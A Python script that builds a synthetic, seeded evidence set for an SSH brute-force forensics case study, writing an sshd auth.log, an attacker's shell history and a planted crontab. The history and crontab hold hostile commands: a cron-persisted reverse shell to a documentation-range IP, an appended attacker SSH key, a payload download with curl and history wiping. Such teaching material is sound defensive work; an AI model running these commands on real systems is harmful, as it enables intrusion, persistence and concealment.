#!/usr/bin/env python3
"""
generate_case.py

Builds the synthetic evidence set for the SSH brute force case study.
Everything is seeded, so running this again produces byte-identical files.
That is the point: anyone can regenerate the evidence and check the
conclusions in REPORT.md against it.

Produces:
  evidence/auth.log        sshd log for the target host
  evidence/bash_history    the attacker's shell history after they got in
  evidence/crontab.txt     the persistence they left behind

Nothing here is real. IP addresses come from the RFC 5737 documentation
ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24).
"""

import os
import random
from datetime import datetime, timedelta

SEED = 20261214
HOST = "web-01"
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "evidence")

ATTACKER = "203.0.113.57"
SECOND_SCANNER = "198.51.100.212"
ADMIN_IP = "192.0.2.10"
DEV_IP = "192.0.2.25"

WORDLIST_USERS = ["root", "admin", "ubuntu", "test", "oracle", "postgres",
                  "git", "deploy", "backup", "user", "ftp", "pi"]


def syslog_ts(dt):
    return dt.strftime("%b %d %H:%M:%S").replace(" 0", "  ", 1) if dt.day < 10 else dt.strftime("%b %d %H:%M:%S")


def line(dt, pid, msg):
    return f"{syslog_ts(dt)} {HOST} sshd[{pid}]: {msg}\n"


def main():
    rng = random.Random(SEED)
    os.makedirs(OUT, exist_ok=True)
    lines = []
    pid = 4100

    def nextpid():
        nonlocal pid
        pid += rng.randint(1, 4)
        return pid

    t = datetime(2026, 12, 14, 2, 55, 0)

    # Normal background: admin logs in with a key, dev logs in with a key.
    lines.append(line(t, nextpid(), f"Accepted publickey for sysadmin from {ADMIN_IP} port 51022 ssh2: ED25519 SHA256:k9Q1f0ZkL3p8s6d9xYv2sQ0mA3jW7c5nR4tB8eU1hGk"))
    lines.append(line(t, pid, "pam_unix(sshd:session): session opened for user sysadmin(uid=1001) by (uid=0)"))
    t += timedelta(minutes=6, seconds=13)
    lines.append(line(t, nextpid(), f"Accepted publickey for dev from {DEV_IP} port 50218 ssh2: ED25519 SHA256:Q2mN8vB4xC6zL1kP9sD3fG5hJ7rT0yW2eA4iO6uX8cV"))
    lines.append(line(t, pid, "pam_unix(sshd:session): session opened for user dev(uid=1002) by (uid=0)"))

    # A low and slow scanner that never gets in. It is noise, but realistic noise.
    t2 = datetime(2026, 12, 14, 3, 0, 30)
    for _ in range(6):
        u = rng.choice(["root", "admin", "pi"])
        p = nextpid()
        lines.append(line(t2, p, f"Invalid user {u} from {SECOND_SCANNER} port {rng.randint(40000, 60000)}"))
        lines.append(line(t2, p, f"Failed password for invalid user {u} from {SECOND_SCANNER} port {rng.randint(40000, 60000)} ssh2"))
        t2 += timedelta(minutes=rng.randint(2, 4), seconds=rng.randint(0, 59))

    # The real attacker: fast password spray against a user list, then success on 'deploy'.
    t = datetime(2026, 12, 14, 3, 12, 7)
    attempts = 0
    for u in WORDLIST_USERS:
        tries = 1 if u in ("root", "ftp", "pi") else rng.randint(2, 3)
        for _ in range(tries):
            p = nextpid()
            port = rng.randint(40000, 60000)
            if u in ("sysadmin", "dev", "deploy", "root"):
                lines.append(line(t, p, f"Failed password for {u} from {ATTACKER} port {port} ssh2"))
            else:
                lines.append(line(t, p, f"Invalid user {u} from {ATTACKER} port {port}"))
                lines.append(line(t, p, f"Failed password for invalid user {u} from {ATTACKER} port {port} ssh2"))
            attempts += 1
            t += timedelta(seconds=rng.randint(8, 22))

    # Success: weak password on the deploy account.
    t_success = t + timedelta(seconds=11)
    p = nextpid()
    lines.append(line(t_success, p, f"Accepted password for deploy from {ATTACKER} port 44712 ssh2"))
    lines.append(line(t_success, p, "pam_unix(sshd:session): session opened for user deploy(uid=1003) by (uid=0)"))

    # Attacker's session ends about 9 minutes later.
    t_end = t_success + timedelta(minutes=9, seconds=4)
    lines.append(line(t_end, p, "Received disconnect from 203.0.113.57 port 44712:11: disconnected by user"))
    lines.append(line(t_end, p, "Disconnected from user deploy 203.0.113.57 port 44712"))
    lines.append(line(t_end, p, "pam_unix(sshd:session): session closed for user deploy"))

    # A second connection from the attacker using the key they planted (publickey, new fingerprint).
    t_back = t_end + timedelta(minutes=17, seconds=40)
    p = nextpid()
    lines.append(line(t_back, p, f"Accepted publickey for deploy from {ATTACKER} port 44918 ssh2: RSA SHA256:x7Tq2Lm9vP0bN4cZ8kR1dF6gH3jS5wE2aY9uI0oQ7eM"))
    lines.append(line(t_back, p, "pam_unix(sshd:session): session opened for user deploy(uid=1003) by (uid=0)"))

    # Remaining normal activity.
    t3 = datetime(2026, 12, 14, 4, 2, 48)
    lines.append(line(t3, nextpid(), f"Accepted publickey for sysadmin from {ADMIN_IP} port 51190 ssh2: ED25519 SHA256:k9Q1f0ZkL3p8s6d9xYv2sQ0mA3jW7c5nR4tB8eU1hGk"))

    lines.sort(key=lambda l: datetime.strptime("2026 " + l[:15], "%Y %b %d %H:%M:%S"))

    with open(os.path.join(OUT, "auth.log"), "w") as fh:
        fh.writelines(lines)

    history = """ls -la
cat /etc/passwd
id
uname -a
cat /etc/os-release
sudo -l
w
ps aux | head -50
cat ~/.ssh/authorized_keys
mkdir -p ~/.ssh
echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC7x7Tq2Lm9vP0bN4cZ8kR1dF6gH3jS5wE2aY9uI0oQ7eMREDACTEDFORCASESTUDY== kali@attacker' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
crontab -l
(crontab -l 2>/dev/null; echo '*/10 * * * * /bin/bash -c "bash -i >& /dev/tcp/203.0.113.57/4444 0>&1"') | crontab -
crontab -l
curl -s http://203.0.113.57:8000/x86_64.tar.gz -o /tmp/.x.tar.gz
cd /tmp && tar xzf .x.tar.gz
ls -la /tmp
rm /tmp/.x.tar.gz
history -c
exit
"""
    with open(os.path.join(OUT, "bash_history"), "w") as fh:
        fh.write(history)

    with open(os.path.join(OUT, "crontab.txt"), "w") as fh:
        fh.write("# crontab -l -u deploy, captured 2026-12-14 04:40 UTC\n")
        fh.write('*/10 * * * * /bin/bash -c "bash -i >& /dev/tcp/203.0.113.57/4444 0>&1"\n')

    print(f"wrote {len(lines)} auth.log lines, {attempts} attacker attempts, to {OUT}")


if __name__ == "__main__":
    main()
